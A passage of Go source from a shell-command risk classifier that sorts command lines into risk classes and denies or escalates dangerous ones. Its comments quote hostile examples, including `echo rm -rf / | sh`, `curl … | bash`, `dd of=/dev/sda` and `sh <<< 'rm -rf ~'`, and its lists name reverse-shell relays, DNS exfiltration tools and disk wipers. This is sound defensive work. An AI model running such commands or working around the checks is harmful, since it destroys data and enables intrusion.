			if paramDepth > 0 || parenLit > 0 || (ch == '(' && current.Len() > 0 && i > 0 && strings.IndexByte("=!+@*?$", input[i-1]) >= 0) {
				if paramDepth == 0 {
					if ch == '(' {
						parenLit++
					} else {
						parenLit--
					}
				}
				current.WriteByte(ch)
				continue
			}
			flush()
			if ch == '(' && i+1 < len(input) && input[i+1] == '(' && commandPosition(tokens) {
				if end, ok := arithmeticEnd(input, i+2, &arithBudget); ok {
					emit("((" + input[i+2:end] + "))")
					i = end + 1
					continue
				}
			}
			emit(string(ch))
			continue
		}

		// Multi-char operators. Every form containing a bare `&` must be
		// matched before the single-char `&` case below, and `&` itself must
		// be an operator: a lone ampersand backgrounds the preceding command
		// and starts a new one (`cat a & curl …`), so treating it as a word
		// character hides everything after it from classification. The
		// redirection spellings (fd duplication and bash's both-stream
		// forms) stay single tokens so they are not mistaken for separators.
		if i+2 < len(input) && (ch != ';' || !lineBreak[i] && !lineBreak[i+1] && !lineBreak[i+2]) {
			switch op3 := input[i : i+3]; op3 {
			case ">>&", "&>>", "<<<", ";;&":
				flush()
				emit(op3)
				i += 2
				continue
			}
		}
		if i+1 < len(input) && (ch != ';' || !lineBreak[i] && !lineBreak[i+1]) {
			op2 := string(input[i]) + string(input[i+1])
			switch op2 {
			case "&&", "||", ">>", ">&", "&>", "|&", "<<", ">|", "<&", ";;", ";&":
				flush()
				emit(op2)
				i++
				continue
			}
		}

		// Single-char operators: |, >, ;, &, <
		// `<` must be an operator so here-strings and file redirects
		// (`xargs rm -rf <<</`, `xargs rm -rf < paths`) are not glued
		// onto the following path as a single non-wipe token.
		switch ch {
		case '|', '>', ';', '&', '<':
			flush()
			emit(string(ch))
			continue
		}

		// Regular character
		current.WriteByte(ch)
	}

	flush()
	return tokens, ops, quoted, inSingle || inDouble
}

// commandPosition reports whether the next word of a token stream would start
// a command: at the beginning, after a separator, after an opening bracket or
// after a keyword that introduces a command list.
func commandPosition(tokens []string) bool {
	if len(tokens) == 0 {
		return true
	}
	switch tokens[len(tokens)-1] {
	case ";", "&&", "||", "&", "|", "|&", "(", ")", "{", "!", ";;", ";&", ";;&",
		"then", "do", "else", "elif", "if", "while", "until", "for", "time", "coproc":
		return true
	}
	return false
}

// arithmeticEnd finds the "))" that closes an arithmetic command whose body
// starts at input[start:], returning the index of the first closing
// parenthesis. Like the shell it balances nested parentheses and skips quoted
// text; a ")" that closes at depth zero without a second ")" right behind it
// means the "((" was really two nested subshells, so it reports false.
func arithmeticEnd(input string, start int, budget *int) (int, bool) {
	depth := 0
	for j := start; j < len(input); j++ {
		if *budget--; *budget < 0 {
			return 0, false
		}
		switch input[j] {
		case '\\':
			j++
		case '\'':
			k := strings.IndexByte(input[j+1:], '\'')
			if k < 0 {
				return 0, false
			}
			if *budget -= k; *budget < 0 {
				return 0, false
			}
			j += k + 1
		case '"':
			j++
			for j < len(input) && input[j] != '"' {
				if *budget--; *budget < 0 {
					return 0, false
				}
				if input[j] == '\\' {
					j++
				}
				j++
			}
		case '(':
			depth++
		case ')':
			if depth > 0 {
				depth--
				continue
			}
			if j+1 < len(input) && input[j+1] == ')' {
				return j, true
			}
			return 0, false
		}
	}
	return 0, false
}

// ── Write command prefixes ─────────────────────────────────────────────
// Not consulted for default fall-through (classification defaults to Safe
// when nothing matches); these gate verbs that write to the filesystem.

var writePrefixes = map[string]bool{
	// echo is deliberately absent: without a redirect it only prints, and
	// treating its operands as write targets made `echo /etc/passwd` and
	// `echo rm -rf / | sh` escalate as system_write. Redirected echo is
	// still a write via isLocalWrite / the redirect scan in isSystemWrite.
	"sed": true, "tee": true,
	"rm": true, "mv": true, "cp": true, "touch": true,
	"mkdir": true, "rmdir": true, "chmod": true, "chown": true,
	// ln / install / chgrp were special-cased for system-path escalation
	// but missing here, so a workspace `ln -s a b` fell through to
	// unknown (deny). They are ordinary local writes; the operand scan
	// still promotes a system or persistence target.
	"ln": true, "install": true, "chgrp": true,
	// Archive tools write extracted/compressed files. List-only forms
	// (`tar -t`, `unzip -l`) still allow — same action as local_write —
	// instead of unknown-deny. `--to-command` / `-I` escalate in
	// isCodeExecution before this set is consulted.
	"tar": true, "unzip": true, "zip": true,
	"gzip": true, "gunzip": true, "pigz": true,
	"xz": true, "unxz": true, "bzip2": true, "bunzip2": true,
	"zstd": true, "unzstd": true, "7z": true, "7za": true,
	"unrar": true, "unar": true, "cpio": true, "jar": true,
	"patch": true, "strip": true, "ssh-keygen": true,
	"pandoc": true, "ffmpeg": true, "convert": true, "magick": true,
	"mktemp": true, "truncate": true, "fallocate": true,
	"dos2unix": true, "unix2dos": true,
	// chattr mutates file attributes (including the immutable flag) the same
	// way chmod mutates permissions; recursive use at a system root is
	// escalated by the same operand scan, and formerly it fell through to
	// Unknown.
	"chattr": true,
	// shred overwrites/removes files like rm. isDestructive escalates it to
	// destructive when aimed at a block device or catastrophic wipe target;
	// otherwise a local-file shred is a write (local_write / system_write).
	"shred": true,
}

// displayVerbs only print their operands. Path-shaped arguments are not
// opened unless there is an output redirect, so resource/system-path
// scans skip them (`echo /etc/passwd`, `printf ~/.ssh/id_rsa`).
var displayVerbs = map[string]bool{
	"echo": true, "printf": true,
}

// projectExecCommands run project-defined recipes/tests (Makefiles,
// pytest) and are code_execution — the same class as `npm test` — rather
// than unknown (deny). They must NOT be added to safeCommands.
var projectExecCommands = map[string]bool{
	"make": true, "gmake": true, "pytest": true, "py.test": true,
	"just": true, "task": true, "jest": true, "vitest": true,
	"bazel": true, "rake": true, "mix": true,
	"rspec": true, "rails": true, "cucumber": true, "tox": true, "nox": true,
}

var systemPrefixes = map[string]bool{
	"sudo": true, "systemctl": true, "service": true,
	"useradd": true, "groupadd": true, "passwd": true,
}

var destructivePrefixes = map[string]bool{
	"dd": true, "mkfs": true, "mkfs.ext4": true, "mkfs.ext3": true,
	"mkfs.ext2": true, "mkfs.xfs": true, "mkfs.btrfs": true,
	"mkfs.vfat": true, "mkfs.fat": true, "mkfs.ntfs": true, "mkfs.f2fs": true,
	"fdisk": true, "parted": true, "mke2fs": true,
	// Partition-table and filesystem-signature destroyers. Each operates on a
	// whole disk/partition and is unrecoverable, so any invocation is treated
	// as destructive (deny-by-default, overridable in godmode for legitimate
	// disk work) — matching the existing mkfs/fdisk handling.
	"sgdisk": true, "gdisk": true, "cfdisk": true, "sfdisk": true,
	"wipefs": true, "blkdiscard": true, "mkswap": true, "badblocks": true,
	"cryptsetup": true, "zerofree": true,
}

var networkPrefixes = map[string]bool{
	"curl": true, "wget": true, "scp": true, "rsync": true,
	"nc": true, "ncat": true, "ssh": true, "sftp": true,
	"ftp": true, "tftp": true, "telnet": true, "git": true,
	// gh is the GitHub CLI: every real gh subcommand talks to the GitHub API.
	// Its verbs are classified individually (see classifyGH).
	"gh": true,
	// reverse-shell / tunnelling relays
	"socat": true, "rclone": true,
	// DNS lookups double as exfiltration channels
	"dig": true, "nslookup": true, "host": true, "drill": true,
	"ping": true, "ping6": true, "traceroute": true, "traceroute6": true,
	"openssl":   true,
	"redis-cli": true, "psql": true, "mysql": true, "pg_isready": true,
	// other downloaders
	"aria2c": true, "axel": true, "httpie": true,
}

var pipedShells = map[string]bool{
	"sh": true, "bash": true, "zsh": true, "fish": true, "dash": true, "ksh": true,
	"ash": true,
}

// embeddedShellInterpreters are programs whose payload (script, expression,
// or file operand) can invoke arbitrary shell commands. They are treated like
// script interpreters: a bare --version/--help query stays safe, but any other
// invocation that supplies code or a file is code execution.
var embeddedShellInterpreters = map[string]bool{
	"awk": true, "gawk": true, "mawk": true, "nawk": true,
	"ed": true, "ex": true, "dc": true,
	"vi": true, "vim": true, "nvim": true, "view": true,
	"emacs": true, "emacsclient": true,
}

var codeEvalPrefixes = map[string]bool{
	"eval": true, "node": true, "python": true, "python3": true,
	"perl": true, "ruby": true, "php": true,
	"java": true,
}

// stdinExecInterpreters read and execute a program from standard input when no
// script file is given (`curl … | python`, `… | perl`, `… | node`). Fed by an
// upstream pipe they are code execution, the non-shell analogue of `… | bash`.
// Kept separate from codeEvalPrefixes because that set includes the `eval`
// builtin, which is not a program a pipe can feed into.
var stdinExecInterpreters = map[string]bool{
	"node": true, "python": true, "python3": true,
	"perl": true, "ruby": true, "php": true,
	// Runtime CLIs that execute a program from stdin when fed a pipe.
	// bun was previously only an install/run prefix, so `cat pwn.js | bun`
	// classified Safe (auto-allow).
	"bun": true, "deno": true,
	"lua": true, "luajit": true,
	"osascript": true,
	"ipython":   true,
}

// remoteRunPrefixes fetch and execute a (possibly remote) package or script
// in one shot — code execution, not a plain install.
var remoteRunPrefixes = map[string]bool{
	"npx": true, "bunx": true, "uvx": true, "pipx": true,
}

var installPrefixes = map[string]bool{
	"npm": true, "pip": true, "pip3": true, "gem": true,
	"cargo": true, "brew": true, "go": true,
	"pnpm": true, "yarn": true, "bun": true, "apk": true,
	"uv":  true,
	"apt": true, "apt-get": true, "yum": true, "dnf": true,
	"dpkg":   true,
	"poetry": true, "pipenv": true, "bundle": true, "composer": true,
	"rustup": true,
	"nvm":    true, "fnm": true, "pyenv": true, "rbenv": true,
	"nodenv": true, "asdf": true,
}

// pkgRunSubcommands identifies project-script invocation. Compile/test
// runners and plugin-loading toolchains are handled by adapterRunsCode,
// retaining execution policy even when their ordinary use is routine.
var pkgRunSubcommands = map[string]map[string]bool{
	"npm": {"start": true, "run": true, "run-script": true, "test": true, "stop": true, "restart": true, "exec": true,
		// npm's aliases and unambiguous prefixes of these verbs.
		"t": true, "tst": true, "tes": true, "rum": true, "urn": true, "run-scrip": true, "x": true, "exe": true,
		"sto": true, "rest": true, "resta": true, "restar": true},
	"pnpm":     {"start": true, "run": true, "test": true, "exec": true},
	"yarn":     {"start": true, "run": true, "test": true, "exec": true},
	"bun":      {"start": true, "run": true, "test": true, "exec": true},
	"cargo":    {"run": true, "bench": true},
	"poetry":   {"run": true, "shell": true},
	"pipenv":   {"run": true, "shell": true},
	"bundle":   {"exec": true},
	"composer": {"run": true, "run-script": true, "exec": true, "test": true},
}

// safeCommands registers tools with benign forms. Execution, mutation,
// output-target and sensitive-resource adapters run before this fallback.
// Adding a tool here requires reviewing its helper and configuration routes.
var safeCommands = map[string]bool{
	// listing / reading files
	"ls": true, "ll": true, "dir": true, "vdir": true, "cat": true, "tac": true,
	"head": true, "tail": true, "less": true, "more": true, "bat": true,
	"nl": true, "wc": true, "file": true, "stat": true, "readlink": true,
	"realpath": true, "basename": true, "dirname": true, "tree": true,
	"du": true, "df": true, "find": true, "locate": true, "mdfind": true,
	// text transforms (stdin→stdout; a > redirect escalates to LocalWrite)
	"grep": true, "egrep": true, "fgrep": true, "rg": true, "ag": true, "ack": true,
	"sort": true, "uniq": true, "cut": true, "paste": true, "column": true,
	"fold": true, "comm": true, "join": true, "look": true, "tr": true,
	"expand": true, "unexpand": true, "fmt": true, "pr": true, "rev": true,
	"diff": true, "cmp": true, "sdiff": true, "colordiff": true, "diffstat": true,
	"jq": true, "yq": true, "xmllint": true, "csvlook": true,
	// hashing / encoding (read-only inspection)
	"strings": true, "od": true, "hexdump": true, "xxd": true,
	"base32": true, "base64": true, "md5sum": true, "sha1sum": true, "sha256sum": true,
	"sha512sum": true, "cksum": true, "b2sum": true, "sum": true, "shasum": true,
	// system / process inspection
	"pwd": true, "printf": true, "date": true, "cal": true, "uptime": true,
	"uname": true, "arch": true, "hostname": true, "nproc": true, "free": true,
	"vmstat": true, "iostat": true, "mpstat": true, "lscpu": true, "lsblk": true,
	"lsmem": true, "lsusb": true, "lspci": true, "lsof": true, "dmesg": true,
	"id": true, "whoami": true, "groups": true, "users": true, "who": true,
	"w": true, "last": true, "getent": true, "ps": true, "pgrep": true,
	"pidof": true, "netstat": true, "ss": true, "locale": true,
	// Signaling a process is reversible (restart it). kill of pid 1 or
	// broadcast pid -1 still escalates in isSystemWrite.
	"kill": true, "pkill": true, "killall": true,
	"getconf": true, "which": true, "whereis": true, "type": true, "hash": true,
	// control / no-op builtins
	"true": true, "false": true, ":": true, "test": true, "[": true,
	"sleep": true, "seq": true, "yes": true, "expr": true, "echo": true,
	"man": true, "info": true, "tldr": true, "help": true, "clear": true,
	// benign shell builtins (navigation, var/job control; no FS/net/priv).
	// NOTE: eval/source/. are deliberately absent — they execute code and
	// are handled as code_execution.
	"cd": true, "pushd": true, "popd": true, "dirs": true, "export": true,
	"unset": true, "set": true, "read": true, "wait": true, "shift": true,
	"return": true, "exit": true, "trap": true, "umask": true, "getopts": true,
	"local": true, "declare": true, "typeset": true, "readonly": true,
	"alias": true, "unalias": true, "jobs": true, "bg": true, "fg": true,
	"disown": true, "let": true, "ulimit": true, "times": true, "history": true,
	"break": true, "continue": true,
	// crontab listing/help is Safe; isPersistenceWrite escalates installs
	// (`crontab file`, `crontab -`) before this set is consulted.
	"crontab": true,
	// common modern read-only CLIs (ls/find/cat/ps/df/du/diff/hex viewers)
	"fd": true, "fdfind": true, "eza": true, "exa": true, "lsd": true,
	"htop": true, "btop": true, "glances": true, "pstree": true, "procs": true,
	"top": true,
	"duf": true, "dust": true, "delta": true, "hexyl": true, "glow": true,
	// Toolchain metadata and inspection forms. Project/plugin execution
	// and formatting writes are classified by their adapters first.
	"gofmt": true, "goimports": true, "gofumpt": true,
	"golangci-lint": true, "staticcheck": true, "golint": true,
	"rustc": true, "rustfmt": true,
	"gcc": true, "g++": true, "c++": true, "clang": true, "clang++": true, "cc": true,
	"javac": true,
	"tsc":   true, "eslint": true, "prettier": true,
	"ruff": true, "black": true, "mypy": true, "flake8": true, "isort": true,
	"cmake": true, "ninja": true, "meson": true,
	"mvn": true, "mvnw": true, "gradle": true, "gradlew": true,
	"dotnet": true, "sbt": true,
	"swiftc": true, "kotlinc": true,
	// More formatters / linters (workspace-reversible).
	"rubocop": true, "stylua": true, "yapf": true, "autopep8": true,
	"shfmt": true, "shellcheck": true, "hadolint": true, "yamllint": true,
	"rust-analyzer": true,
	// Binary / host inspect (read-only).
	"objdump": true, "nm": true, "otool": true, "ldd": true, "readelf": true,
	"ip": true, "ifconfig": true,
	"ssh-add": true, "gpg": true, "gpg2": true,
	"ffprobe": true, "identify": true,
	"gdb": true, "lldb": true,
	"sqlite3": true, "swift": true,
	"printenv": true,
	"uuidgen":  true, "ncal": true, "factor": true, "bc": true,
	"units": true, "iconv": true, "pkg-config": true,
	"cloc": true, "tokei": true, "scc": true,
	"protoc": true, "buf": true,
	"sysctl": true, "sync": true,
}

// ── Classifier ─────────────────────────────────────────────────────────

// Recursion bounds command substitutions and nested shell/eval payloads.
// Static variable expansion has its own byte bound in analysis.go.
const maxSubstDepth = 64

// Classify returns the highest-ranked display class from Analyze. Policy
// callers must use ActionForCommand so independent denials cannot be masked.
func Classify(cmd string) RiskClass {
	return Analyze(cmd).Class()
}

// classifyPipelineIn classifies one command segment that may contain pipes.
// Each pipe stage is classified independently — so `true | dd of=/dev/sda`
// is seen as the dd, not just the harmless `true` at the head — and a stage
// that pipes INTO a shell interpreter is treated as code execution
// (`curl … | bash`). The worst stage wins. repos carries the git
// working-directory context of each stage and must line up with the pipe
// stages; any other length is treated as unknown for every stage.
func classifyPipelineIn(tokens []string, repos []*gitRepoCtx, depth int) RiskClass {
	stages := splitPipes(tokens)
	if len(repos) != len(stages) {
		repos = make([]*gitRepoCtx, len(stages))
	}
	worst := Safe
	for idx, stage := range stages {
		// idx > 0 means this stage receives piped input from the previous one.
		worst = worstOf(worst, classifyStageIn(stage, idx > 0, repos[idx]))
		if idx == 0 {
			worst = worstOf(worst, classifyArgvComposerLiteralInput(stage, repos[idx], depth))
		}
		worst = worstOf(worst, classifyShellHereString(stage))
		// File-fed xargs/parallel (`xargs -a paths rm -rf`, `parallel -a cmds`,
		// `xargs rm -rf < file`) reads argv from an external file even when an
		// upstream pipe stage is present (stdin is ignored under -a/--arg-file).
		worst = worstOf(worst, classifyXargsFileInput(stage))
		if idx > 0 {
			// A pipe-fed argv composer turns upstream stdout into command
			// arguments, so `echo "/" | xargs rm -rf` executes `rm -rf /`
			// even though no stage literally contains that command.
			worst = worstOf(worst, classifyArgvComposerSink(stages[:idx], stage, repos[idx], depth))
			// A pipe-fed shell executes its stdin as a script. When that
			// stdin is a static literal, classify the payload as a command
			// so `echo rm -rf / | sh` is destructive, not merely
			// code_execution (prompt).
			worst = worstOf(worst, classifyPipedShellSink(stages[:idx], stage))
		}
	}
	return worst
}

// classifyArgvComposerSink handles a pipe stage whose command is reached
// through an argv composer (xargs / GNU parallel / xe) while receiving
// piped stdin. The composer appends each line of stdin to the inner command
// line, so the effective command is `inner <payload>…` even though the
// payload never appears as a token of the sink stage.
//
// When the upstream pipeline is a statically determinable literal producer
// (`echo <args>` / `printf <args>`) the payload tokens are composed onto the
// inner command and the composition is classified — `echo "/" | xargs rm -rf`
// then classifies exactly like `rm -rf /` (destructive). When the payload is
// not statically determinable (`cat file | …`, `find … | …`, variables) and
// the inner verb can turn a piped path into destructive or system-level
// damage, the pipeline fails closed as Unknown (deny-by-default): the same
// treatment an unrecognised verb gets, because the command that will actually
// run is unknowable at classification time.
func classifyArgvComposerSink(upstream [][]string, stage []string, repo *gitRepoCtx, depth int) RiskClass {
	inner, ok := argvComposerInnerCommand(stage)
	if !ok {
		return Safe
	}
	text, static := staticPipeText(upstream)
	if hs, ok := hereStringText(stage); ok {
		text, static = hs, true
	}
	comps, over := argvComposeBounded(stage, text, static)
	if over {
		return Unknown
	}
	if len(comps) > 0 {
		shellParallel := parallelUsesShell(stage)
		worst := Safe
		for _, c := range comps {
			worst = worstOf(worst, classifyStageIn(c, false, repo))
			if shellParallel {
				worst = worstOf(worst, classifyParallelComposed(c, depth))
			}
		}
		return worst
	}
	if len(inner) == 0 {
		// GNU parallel with no command runs each input line as a command.
		if argvComposerName(stage) == "parallel" && !static && !strings.Contains(strings.Join(stage, " "), ":::") {
			return Unknown
		}
		return Safe
	}
	if static {
		return classifyStageIn(inner, false, repo)
	}
	if xargsInnerDangerous(inner) {
		return Unknown
	}
	return xargsDynamicArgvRisk(inner, composerReplaceString(stage))
}

// xargsDynamicArgvRisk is the floor for an argv composer whose argument list
// comes from input the classifier cannot see. A command that takes its
// program, expression or verb from its first argument (a shell, an
// interpreter, awk, sed, find, a VCS or kill front end, a wrapper with
// nothing behind it) runs whatever that input holds. A command with a fixed
// non-option argument of its own keeps its ordinary classification: the input
// only extends it. Options and words holding the replace string (ph, or {})
// are not fixed arguments. With fully dynamic arguments the result is the
// command's worst case: pure readers stay safe, local writers are
// local_write, curl and wget upload, everything else is code_execution.
func xargsDynamicArgvRisk(inner []string, ph string) RiskClass {
	if len(inner) == 0 {
		return Safe
	}
	unwrapped, _ := unwrapWrappers(inner)
	if len(unwrapped) == 0 {
		// Only wrappers (`nohup`, `timeout 5`): the input is the command.
		return CodeExecution
	}
	name := commandName(unwrapped[0])
	if pipedShells[name] && shellInlineScriptIndex(unwrapped) < 0 {
		// No script of its own (a bare shell, or `-c` with nothing after it):
		// the input supplies the script or its file.
		return CodeExecution
	}
	if !xargsHasFixedArgument(name, unwrapped, ph) {
		if cls, ok := dynamicArgvClass[name]; ok {
			return cls
		}
		return CodeExecution
	}
	return Safe
}

// xargsHasFixedArgument reports whether the command line carries a non-option
// word of its own that is not the replace string. find, fd and the kill
// family take tests, actions or signals from their arguments, so appended
// input is never harmless to them.
func xargsHasFixedArgument(name string, words []string, ph string) bool {
	switch name {
	case "find", "fd", "fdfind", "kill", "pkill", "killall":
		return false
	case "git":
		sub, _ := gitSubcommandAndArgs(words)
		return sub != "" && !xargsPlaceholderWord(sub, ph)
	}
	for _, w := range words[1:] {
		if w != "" && !strings.HasPrefix(w, "-") {
			// The first operand decides: when it is the replace string the
			// input supplies the script or verb.
			return !xargsPlaceholderWord(w, ph)
		}
	}
	return false
}

func xargsPlaceholderWord(w, ph string) bool {
	return strings.Contains(w, "{}") || (ph != "" && strings.Contains(w, ph))
}

// composerReplaceString returns the replace string a stage's argv composer
// defines (-I STR, -i, --replace), or "".
func composerReplaceString(stage []string) string {
	inner, ok := argvComposerInnerCommand(stage)
	idx := argvComposerIndex(stage)
	if !ok || idx < 0 || len(stage)-len(inner) <= idx+1 {
		return ""
	}
	return xargsReplaceString(stage[idx+1 : len(stage)-len(inner)])
}

// dynamicArgvClass is the worst case of a command whose every argument is
// supplied at run time. Commands not listed (sort, uniq, file, xxd, less,
// date, … : options can write or execute) are code_execution.
var dynamicArgvClass = func() map[string]RiskClass {
	m := map[string]RiskClass{}
	for _, n := range []string{"grep", "egrep", "fgrep", "rg", "cat", "head", "tail", "wc", "ls", "stat",
		"echo", "printf", "basename", "dirname", "sha256sum", "sha1sum", "sha512sum", "md5sum", "md5",
		"shasum", "realpath", "readlink", "du", "tr", "cut", "true", "false", "test", "diff", "cmp",
		"nl", "tac", "jq"} {
		m[n] = Safe
	}
	for _, n := range []string{"touch", "gzip", "gunzip", "mkdir", "gofmt", "black", "prettier"} {
		m[n] = LocalWrite
	}
	m["curl"], m["wget"] = NetworkUpload, NetworkUpload
	return m
}()

// classifyArgvComposerLiteralInput classifies the commands an argv composer
// runs from input written on its own line: parallel's `:::` argument sources
// and a here-string on standard input.
func classifyArgvComposerLiteralInput(stage []string, repo *gitRepoCtx, depth int) RiskClass {
	text, static := hereStringText(stage)
	comps, over := argvComposeBounded(stage, text, static)
	if over {
		return Unknown
	}
	shellParallel := parallelUsesShell(stage)
	worst := Safe
	for _, c := range comps {
		worst = worstOf(worst, classifyStageIn(c, false, repo))
		if shellParallel {
			worst = worstOf(worst, classifyParallelComposed(c, depth))
		}
	}
	return worst
}

// classifyParallelComposed re-analyzes a command line that GNU parallel joins
// with spaces and executes via $SHELL -c (when -q/--quote is absent), catching
// shell operators and substitutions inside `:::` or piped arguments.
func classifyParallelComposed(c []string, depth int) RiskClass {
	if len(c) == 0 {
		return Safe
	}
	joined := strings.Join(c, " ")
	if !strings.ContainsAny(joined, ";|&`$<>()\n") {
		return Safe
	}
	if depth >= maxSubstDepth {
		return Unknown
	}
	return analyzeWithState(joined, depth+1, nil).Class()
}

// xargsInnerDangerous reports whether the command an argv composer runs is,
// once execution wrappers (nohup, timeout, env, sudo, command, …) are
// stripped, a verb that xargsDangerousVerb fails closed on. Without the
// unwrap `xargs nohup rm -rf` hid the real verb behind the wrapper.
func xargsInnerDangerous(inner []string) bool {
	if len(inner) == 0 {
		return false
	}
	if xargsDangerousVerb(commandName(inner[0])) {
		return true
	}
	unwrapped, _ := unwrapWrappers(inner)
	return len(unwrapped) > 0 && xargsDangerousVerb(commandName(unwrapped[0]))
}

// classifyPipedShellSink composes a statically determinable upstream
// payload onto a pipe-fed shell and classifies it as a command. Dynamic
// payloads stay at the CodeExecution floor already set by classifyStage.
// Unknown compositions are ignored so `echo hi | bash` does not degrade
// from code_execution (prompt) to unknown (deny).
func classifyPipedShellSink(upstream [][]string, stage []string) RiskClass {
	cmdTokens, _ := unwrapWrappers(stage)
	if len(cmdTokens) == 0 {
		return Safe
	}
	if !pipedShells[commandName(cmdTokens[0])] {
		return Safe
	}
	text, static := staticPipeText(upstream)
	text = strings.TrimSpace(strings.ReplaceAll(text, "\x00", " "))
	if !static || text == "" {
		return Safe
	}
	cls := Classify(text)
	if cls == Unknown {
		return Safe
	}
	return cls
}

// classifyShellHereString classifies the script a shell reads from a literal
// here-string (`sh <<< 'rm -rf ~'`) as a command, like the same text piped in.
// A script that cannot be judged keeps the code_execution floor.
func classifyShellHereString(stage []string) RiskClass {
	cmd, _ := unwrapWrappers(stage)
	if len(cmd) == 0 || !pipedShells[commandName(cmd[0])] || shellInlineScriptIndex(cmd) >= 0 {
		return Safe
	}
	text, ok := hereStringText(cmd)
	text = strings.TrimSpace(text)
	if !ok || text == "" {
		return Safe
	}
	if cls := Classify(text); cls != Unknown {
		return cls
	}
	return Safe
}

// classifyXargsFileInput fails closed when a (non-pipe) xargs invocation
// reads its argv from a file or input redirect. `xargs -a paths rm -rf`
// and `xargs rm -rf < paths` execute whatever paths the file contains;
// like `cat paths | xargs rm -rf` that is Unknown when the inner verb is
// dangerous. A here-string (`<<< /`) already puts the payload on the
// command line, so it is not treated as an external source.
func classifyXargsFileInput(stage []string) RiskClass {
	inner, ok := argvComposerInnerCommand(stage)
	if !ok || !xargsHasExternalArgSource(stage) {
		return Safe
	}
	if len(inner) == 0 {
		// GNU parallel with no command runs each line of its file as one.
		if argvComposerName(stage) == "parallel" {
			return CodeExecution
		}
		return Safe
	}
	if xargsInnerDangerous(inner) {
		return Unknown
	}
	return xargsDynamicArgvRisk(inner, composerReplaceString(stage))
}

func xargsHasExternalArgSource(tokens []string) bool {
	// The composer's own options (read with the shared grammar, so -a inside
	// a cluster such as -0a or -ta counts) end where its command begins.
	if inner, ok := argvComposerInnerCommand(tokens); ok {
		if idx := argvComposerIndex(tokens); idx >= 0 && len(tokens)-len(inner) > idx+1 {
			opts := tokens[idx+1 : len(tokens)-len(inner)]
			if xargsGrammar.parse(opts).has("-a", "--arg-file") {
				return true
			}
		}
	}
	for _, t := range tokens {
		if t == "-a" || strings.HasPrefix(t, "--arg-file") {
			return true
		}
		// Fused short form: -apaths / -a/tmp/paths (but not --anything).
		if strings.HasPrefix(t, "-a") && !strings.HasPrefix(t, "--") && t != "-a" {
			return true
		}
		// GNU parallel file-backed argv: `:::: file` (and fused `::::file`).
		// Distinct from `::: args` which puts the payload on the command line.
		if t == "::::" || strings.HasPrefix(t, "::::") {
			return true
		}
		// Input redirect of a file. Here-strings (`<<<`) carry their
		// payload as a later token and are not external sources.
		if t == "<" || t == "<<" {
			return true
		}
		if strings.HasPrefix(t, "<") && !strings.HasPrefix(t, "<<<") {
			return true
		}
	}
	return false
}

// argvComposers turn stdin (or -a/--arg-file) lines into extra argv for
// an inner command. They share the xargs composition / fail-closed path.
var argvComposers = map[string]bool{
	"xargs":    true,
	"parallel": true,
	"xe":       true,
}

// argvComposerInnerCommand returns the tokens of the command an argv
// composer in the stage's leading wrapper chain will execute. ok reports
// whether such a composer was found; a bare xargs (default command is
// echo) yields an empty inner slice with ok=true.
func argvComposerInnerCommand(tokens []string) (inner []string, ok bool) {
	i := 0
	for i < len(tokens) && isAssignment(tokens[i]) {
		i++ // leading VAR=value assignment prefix
	}
	for i < len(tokens) {
		name := commandName(tokens[i])
		if argvComposers[name] {
			i++
			for i < len(tokens) {
				t := tokens[i]
				// GNU parallel `:::: file` is an argv source, not the inner
				// command. Skip it (and a fused `::::file`) so the real verb
				// is classified and the file source is still fail-closed.
				if t == "::::" && i+1 < len(tokens) {
					i += 2
					continue
				}
				if strings.HasPrefix(t, "::::") && t != "::::" {
					i++
					continue
				}
				if t == "--" {
					return tokens[i+1:], true
				}
				if !strings.HasPrefix(t, "-") || t == "-" {
					return tokens[i:], true
				}
				// Option flags. A value-taking option consumes its value so
				// the value is not mistaken for the inner command. `--replace`
				// without `=` does NOT take a value (`xargs --replace rm`
				// means replace-str defaults to `{}` and `rm` is the command);
				// `--replace=foo` carries its value in the word.
				_, i = wrapperSpecs[name].option(tokens, i)
			}
			return nil, true
		}
		step, isWrapper := wrapperAt(tokens, i)
		if !isWrapper {
			return nil, false
		}
		i = step.next
	}
	return nil, false
}

// staticPipePayload returns the literal tokens an upstream pipeline feeds
// into the sink's stdin when they are statically determinable: a single
// producer stage of `echo <args>` or `printf <args>` with no shell
// substitutions or variable expansions in its arguments. The tokens are the
// producer's decoded output split on whitespace and NUL, the way an argv
// composer splits its input. Anything else (file readers, find, command
// output, $VARS, multi-stage transforms) is not statically determinable and
// reports ok=false.
func staticPipePayload(upstream [][]string) (payload []string, ok bool) {
	text, ok := staticPipeText(upstream)
	if !ok {
		return nil, false
	}
	return strings.FieldsFunc(text, func(r rune) bool {
		return r == 0 || unicode.IsSpace(r)
	}), true
}

// staticPipeText returns the exact bytes a single `echo` / `printf` producer
// writes to the pipe, with backslash escapes and printf format directives
// decoded (both programs decode them before the sink sees the data). It
// reports ok=false whenever the output cannot be determined statically.
func staticPipeText(upstream [][]string) (text string, ok bool) {
	if len(upstream) != 1 {
		return "", false
	}
	stage := upstream[0]
	if len(stage) == 0 {
		return "", false
	}
	// `env echo / | xargs rm` and `command echo / | xargs rm` are the
	// same static producer as bare echo once wrappers are stripped.
	if unwrapped, _ := unwrapWrappers(stage); len(unwrapped) > 0 {
		stage = unwrapped
	}
	var args []string
	switch commandName(stage[0]) {
	case "echo":
		args = stage[1:]
		for len(args) > 0 && isEchoFlagCluster(args[0]) {
			args = args[1:]
		}
	case "printf":
		args = stage[1:]
		for len(args) > 0 && strings.HasPrefix(args[0], "-") {
			args = args[1:]
		}
	default:
		return "", false
	}
	for _, a := range args {
		// A token containing $ or a backtick expands at runtime, so the real
		// payload is not statically determinable.
		if strings.ContainsAny(a, "$`") {
			return "", false
		}
	}
	if commandName(stage[0]) == "printf" {
		return printfOutput(args)
	}
	// echo may interpret escapes (-e, or always in some shells), so decode
	// whenever a backslash is present; decoding is the stricter reading.
	joined := strings.Join(args, " ")
	if strings.Contains(joined, `\`) {
		var out []byte
		out, _ = decodeEscapes(out, joined, false)
		return string(out), true
	}
	return joined, true
}

// isEchoFlagCluster reports whether tok is an echo option such as -n, -e,
// -E, -ne or -neE.
func isEchoFlagCluster(tok string) bool {
	if len(tok) < 2 || tok[0] != '-' {
		return false
	}
	for _, r := range tok[1:] {
		if r != 'n' && r != 'e' && r != 'E' {
			return false
		}
	}
	return true
}

// decodeEscapes appends s to out with backslash escapes decoded as echo -e,
// printf %b and a printf format do. The second result is false when a `\c`
// escape cuts the output short. inFormat selects the printf-format flavour of
// octal escapes (`\NNN`); echo and %b also accept `\0NNN`.
func decodeEscapes(out []byte, s string, inFormat bool) ([]byte, bool) {
	for i := 0; i < len(s); {
		if s[i] != '\\' {
